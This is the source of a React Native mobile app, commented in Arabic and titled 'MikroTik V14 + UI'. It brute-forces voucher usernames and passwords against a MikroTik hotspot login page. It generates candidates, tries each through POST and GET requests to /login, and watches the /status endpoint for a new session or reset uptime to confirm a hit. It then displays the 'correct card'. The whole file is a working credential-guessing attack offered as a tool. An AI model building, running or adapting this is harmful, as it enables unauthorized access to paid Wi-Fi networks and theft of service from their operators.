import React, { useState, useRef, useEffect } from 'react';
import { SafeAreaView, Text, View, StyleSheet, TextInput, TouchableOpacity, ScrollView } from 'react-native';
import AsyncStorage from '@react-native-async-storage/async-storage';

const STATUS_PATH = "/status?var=callBack";
const FRESH_UPTIME_SECONDS = 15;

export default function App() {
  // إعدادات الواجهة (من الكود البسيط)
  const [url, setUrl] = useState('http://192.168.1.1/login');
  const [networkType, setNetworkType] = useState('1'); // 1: يوزر، 2: يوزر+باس مخفي، 3: يوزر+باس
  const [charSet, setCharSet] = useState('1'); // 1: أرقام، 2: حروف، 3: الاثنين
  
  // إعدادات اليوزر
  const [length, setLength] = useState('4');
  const [prefix, setPrefix] = useState('');
  const [suffix, setSuffix] = useState('');
  
  // إعدادات الباسورد (للنوع 3)
  const [passLength, setPassLength] = useState('4');
  const [passPrefix, setPassPrefix] = useState('');
  const [passSuffix, setPassSuffix] = useState('');
  const [passCharSet, setPassCharSet] = useState('1');
  
  const [attempts, setAttempts] = useState('1000');
  const [keyword, setKeyword] = useState('status'); // الكلمة المفتاحية
  const [networkName, setNetworkName] = useState('default_net'); // لحفظ المحاولات
  
  // متغيرات الحالة
  const [logs, setLogs] = useState('التطبيق جاهز (V14 Engine + UI)...');
  const [isRunning, setIsRunning] = useState(false);
  const [foundCard, setFoundCard] = useState('');
  const [progress, setProgress] = useState(0);
  
  const stopRef = useRef(false);
  const historyRef = useRef(new Set());

  // تحميل المحاولات السابقة (من الكود V14)
  useEffect(() => {
    loadHistory();
  }, []);

  const loadHistory = async () => {
    try {
      const saved = await AsyncStorage.getItem(`history_${networkName}`);
      if (saved) historyRef.current = new Set(JSON.parse(saved));
    } catch (e) {}
  };

  const saveHistory = async () => {
    try {
      await AsyncStorage.setItem(`history_${networkName}`, JSON.stringify(Array.from(historyRef.current)));
    } catch (e) {}
  };

  const getChars = (type) => {
    if (type === '1') return "0123456789";
    if (type === '2') return "abcdefghijklmnopqrstuvwxyz";
    return "1234567890abcdefghijklmnopqrstuvwxyz";
  };

  // التوليد الذكي (يدعم zfill للأرقام و random sample للحروف)
  const generateString = (chars, len) => {
    if (chars === "0123456789") {
      // مثل zfill في بايثون (مثلاً 0001)
      const max = Math.pow(10, len) - 1;
      const num = Math.floor(Math.random() * (max + 1));
      return String(num).padStart(len, '0');
    } else {
      let res = "";
      let c = chars;
      while (c.length < len) c += chars;
      for (let i = 0; i < len; i++) res += c.charAt(Math.floor(Math.random() * c.length));
      return res;
    }
  };

  const generateVoucher = () => {
    const uLen = (parseInt(length) || 4) - (prefix.length + suffix.length);
    const uChars = getChars(charSet);
    const userBody = generateString(uChars, uLen > 0 ? uLen : 1);
    const username = prefix + userBody + suffix;

    let password = "";
    if (networkType === '2') {
      password = username; // باس مخفي = اليوزر
    } else if (networkType === '3') {
      const pLen = (parseInt(passLength) || 4) - (passPrefix.length + passSuffix.length);
      const pChars = getChars(passCharSet);
      const passBody = generateString(pChars, pLen > 0 ? pLen : 1);
      password = passPrefix + passBody + passSuffix;
    }

    const key = `${username}|${password}`;
    if (!historyRef.current.has(key)) {
      historyRef.current.add(key);
      saveHistory();
      return { username, password };
    }
    return null;
  };

  // دالة جلب الحالة (V14)
  const getStatus = async (baseUrl) => {
    try {
      const res = await fetch(baseUrl + STATUS_PATH, {
        headers: { 'Accept': 'application/json', 'X-Requested-With': 'XMLHttpRequest' }
      });
      const text = await res.text();
      const s = text.indexOf('{'), e = text.lastIndexOf('}');
      if (s !== -1 && e > s) return JSON.parse(text.substring(s, e + 1));
      return null;
    } catch { return null; }
  };

  const parseUptime = (s) => {
    if (!s) return -1;
    const m = s.match(/^(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$/);
    if (!m) return -1;
    return (parseInt(m[1]||0) * 86400) + (parseInt(m[2]||0) * 3600) + (parseInt(m[3]||0) * 60) + parseInt(m[4]||0);
  };

  // المحاولة المزدوجة (POST + GET) مع فحص uptime (V14 + Simple)
  const tryLogin = async (voucher, baseUrl) => {
    const { username, password } = voucher;

    // 1. فحص الحالة قبل
    const before = await getStatus(baseUrl);
    const beforeActive = before && (before.logged_in === true || before.logged_in === 'true' || before.logged_in === '1');
    const beforeUptime = before ? parseUptime(String(before.uptime || '').trim()) : -1;

    // 2. إرسال POST /login
    try {
      const body = `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&dst=${encodeURIComponent(baseUrl + '/')}`;
      const res = await fetch(baseUrl + '/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: body
      });
      
      // فحص الكلمة المفتاحية (من الكود البسيط)
      const resText = await res.text();
      if (keyword && resText.includes(keyword)) return { success: true, status: { username } };
      
    } catch (e) {}

    // 3. الفحص السريع (V14)
    const checks = [0, 150, 400];
    for (let i = 0; i < checks.length; i++) {
      if (i > 0) await new Promise(r => setTimeout(r, checks[i] - checks[i-1]));
      const st = await getStatus(baseUrl);
      if (!st) continue;

      const u = String(st.username || '').trim();
      const nowActive = st.logged_in === true || st.logged_in === 'true' || st.logged_in === '1';
      const nowUptime = parseUptime(String(st.uptime || '').trim());

      if (u && u === username) return { success: true, status: st };
      if (nowActive) {
        if (beforeUptime > 30 && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
        if (!beforeActive && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
      }
      if (nowActive && !beforeActive) return { success: true, status: st };
    }

    // 4. محاولة GET /login (V14)
    try {
      const getUrl = `${baseUrl}/login?username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&dst=${encodeURIComponent(baseUrl + '/')}`;
      const res = await fetch(getUrl);
      const resText = await res.text();
      if (keyword && resText.includes(keyword)) return { success: true, status: { username } };
    } catch(e) {}

    await new Promise(r => setTimeout(r, 400));
    const st2 = await getStatus(baseUrl);
    if (st2) {
      const u2 = String(st2.username || '').trim();
      const nowUptime2 = parseUptime(String(st2.uptime || '').trim());
      if (u2 === username) return { success: true, status: st2 };
      if (beforeUptime > 30 && nowUptime2 >= 0 && nowUptime2 <= FRESH_UPTIME_SECONDS) return { success: true, status: st2 };
    }
    return { success: false, status: null };
  };

  const handleStart = async () => {
    setIsRunning(true);
    stopRef.current = false;
    setFoundCard('');
    setProgress(0);
    
    const baseUrl = url.trim().startsWith('http') ? url.trim() : 'http://' + url.trim();
    const count = parseInt(attempts) || 100;
    
    setLogs(`بدء التخمين على: ${baseUrl}\nنوع الشبكة: ${networkType}`);

    for (let i = 1; i <= count; i++) {
      if (stopRef.current) { setLogs(prev => prev + '\n⏹ تم الإيقاف.'); break; }
      
      const voucher = generateVoucher();
      if (!voucher) { 
        setLogs('تم استنفاد كل الاحتمالات في هذه الشبكة!'); 
        break; 
      }

      setLogs(`[${i}/${count}] جرب: ${voucher.username} ${voucher.password ? '| باس: ' + voucher.password : ''}`);
      setProgress(Math.round((i / count) * 100));

      const res = await tryLogin(voucher, baseUrl);

      if (res.success) {
        setFoundCard(voucher.username);
        setLogs(`🎉🎉🎉 نجحنا!\nاليوزر: ${voucher.username}\nالباس: ${voucher.password || 'لا يوجد'}\nUptime: ${res.status?.uptime || '-'}`);
        break;
      }
      await new Promise(r => setTimeout(r, 500)); // التأخير المدروس
    }
    setIsRunning(false);
  };

  return (
    <SafeAreaView style={styles.container}>
      <ScrollView contentContainerStyle={styles.scroll}>
        <Text style={styles.headerTitle}>MikroTik V14 + UI</Text>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>① إعدادات الشبكة</Text>
          <TextInput style={styles.input} value={url} onChangeText={setUrl} placeholder="http://192.168.1.1/login" />
          <TextInput style={styles.input} value={networkName} onChangeText={setNetworkName} placeholder="اسم الشبكة (لحفظ المحاولات)" />
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>② نوع الشبكة</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, networkType==='1' && styles.btnActive]} onPress={() => setNetworkType('1')}><Text style={styles.btnText}>1) يوزر فقط</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, networkType==='2' && styles.btnActive]} onPress={() => setNetworkType('2')}><Text style={styles.btnText}>2) باس مخفي</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, networkType==='3' && styles.btnActive]} onPress={() => setNetworkType('3')}><Text style={styles.btnText}>3) يوزر+باس</Text></TouchableOpacity>
          </View>
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>③ إعدادات الكرت (اليوزر)</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, charSet==='1' && styles.btnActive]} onPress={() => setCharSet('1')}><Text style={styles.btnText}>أرقام</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='2' && styles.btnActive]} onPress={() => setCharSet('2')}><Text style={styles.btnText}>حروف</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='3' && styles.btnActive]} onPress={() => setCharSet('3')}><Text style={styles.btnText}>الاثنين</Text></TouchableOpacity>
          </View>
          <View style={styles.row}>
            <TextInput style={[styles.input, {flex:1, marginRight:5}]} value={length} onChangeText={setLength} placeholder="الطول" keyboardType="numeric" />
            <TextInput style={[styles.input, {flex:1}]} value={attempts} onChangeText={setAttempts} placeholder="المحاولات" keyboardType="numeric" />
          </View>
          <TextInput style={styles.input} value={prefix} onChangeText={setPrefix} placeholder="البداية الثابتة" />
          <TextInput style={styles.input} value={suffix} onChangeText={setSuffix} placeholder="النهاية الثابتة" />
        </View>

        {networkType === '3' && (
          <View style={styles.card}>
            <Text style={styles.cardTitle}>④ إعدادات الباسورد</Text>
            <View style={styles.row}>
              <TouchableOpacity style={[styles.btnSmall, passCharSet==='1' && styles.btnActive]} onPress={() => setPassCharSet('1')}><Text style={styles.btnText}>أرقام</Text></TouchableOpacity>
              <TouchableOpacity style={[styles.btnSmall, passCharSet==='2' && styles.btnActive]} onPress={() => setPassCharSet('2')}><Text style={styles.btnText}>حروف</Text></TouchableOpacity>
              <TouchableOpacity style={[styles.btnSmall, passCharSet==='3' && styles.btnActive]} onPress={() => setPassCharSet('3')}><Text style={styles.btnText}>الاثنين</Text></TouchableOpacity>
            </View>
            <TextInput style={styles.input} value={passLength} onChangeText={setPassLength} placeholder="طول الباسورد" keyboardType="numeric" />
            <TextInput style={styles.input} value={passPrefix} onChangeText={setPassPrefix} placeholder="بداية الباسورد" />
            <TextInput style={styles.input} value={passSuffix} onChangeText={setPassSuffix} placeholder="نهاية الباسورد" />
          </View>
        )}

        <View style={styles.card}>
          <Text style={styles.cardTitle}>⑤ الكلمة المفتاحية (Keyword)</Text>
          <TextInput style={styles.input} value={keyword} onChangeText={setKeyword} placeholder="default: status" />
        </View>

        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, styles.btnStart]} onPress={handleStart} disabled={isRunning}>
            <Text style={styles.btnText}>▶ ابدأ</Text>
          </TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnStop]} onPress={() => { stopRef.current = true; setIsRunning(false); }} disabled={!isRunning}>
            <Text style={styles.btnText}>⏹ إيقاف</Text>
          </TouchableOpacity>
        </View>

        <View style={styles.progressBg}>
           <View style={[styles.progressFill, {width: `${progress}%`}]} />
        </View>

        {foundCard ? (
          <View style={styles.greenCard}>
            <Text style={styles.greenText}>🎫 الكرت الصحيح: {foundCard}</Text>
          </View>
        ) : null}

        <View style={styles.cardLog}>
          <Text style={styles.cardTitle}>📋 السجل المباشر</Text>
          <Text style={styles.logText}>{logs}</Text>
        </View>
      </ScrollView>
    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  container: { flex: 1, backgroundColor: '#0B0F19' },
  scroll: { padding: 15 },
  headerTitle: { fontSize: 26, fontWeight: 'bold', color: '#00E5FF', textAlign: 'center', marginTop: 10, marginBottom: 20 },
  card: { backgroundColor: '#151C2C', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148' },
  cardTitle: { color: '#00E5FF', fontSize: 15, marginBottom: 10, fontWeight: 'bold' },
  input: { backgroundColor: '#0B0F19', color: '#FFF', padding: 10, borderRadius: 8, marginBottom: 10, borderWidth: 1, borderColor: '#233148' },
  row: { flexDirection: 'row', justifyContent: 'space-between', marginBottom: 10, flexWrap: 'wrap' },
  btnSmall: { backgroundColor: '#233148', padding: 10, borderRadius: 8, flex: 1, marginHorizontal: 2, alignItems: 'center' },
  btnActive: { backgroundColor: '#00E5FF' },
  btnText: { color: '#000', fontWeight: 'bold', fontSize: 12 },
  btn: { padding: 15, borderRadius: 8, alignItems: 'center', flex: 1, marginHorizontal: 5 },
  btnStart: { backgroundColor: '#00E676' },
  btnStop: { backgroundColor: '#FF1744' },
  progressBg: { height: 10, backgroundColor: '#233148', borderRadius: 5, marginVertical: 15, overflow: 'hidden' },
  progressFill: { height: '100%', backgroundColor: '#00E5FF' },
  greenCard: { backgroundColor: '#00E676', padding: 20, borderRadius: 12, alignItems: 'center', marginBottom: 15 },
  greenText: { color: '#000', fontWeight: 'bold' },
  cardLog: { backgroundColor: '#0B0F19', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148', minHeight: 100 },
  logText: { color: '#64FFDA', fontFamily: 'monospace', marginTop: 5, fontSize: 13 },
});
